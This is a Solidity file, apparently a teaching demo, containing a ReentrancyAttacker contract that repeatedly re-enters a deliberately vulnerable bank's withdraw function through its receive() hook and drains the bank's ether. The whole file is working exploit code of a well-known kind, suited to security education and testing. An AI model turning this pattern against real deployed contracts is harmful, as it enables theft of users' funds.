// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./VulnerableBank.sol";

// ATTACK DEMO. DO NOT DEPLOY.
contract ReentrancyAttacker {
    VulnerableBank public bank;

    constructor(VulnerableBank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "need 1 ether");
        bank.deposit{value: 1 ether}();
        bank.withdraw();
    }

    // runs every time the bank sends us ETH
    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw();
        }
    }
}
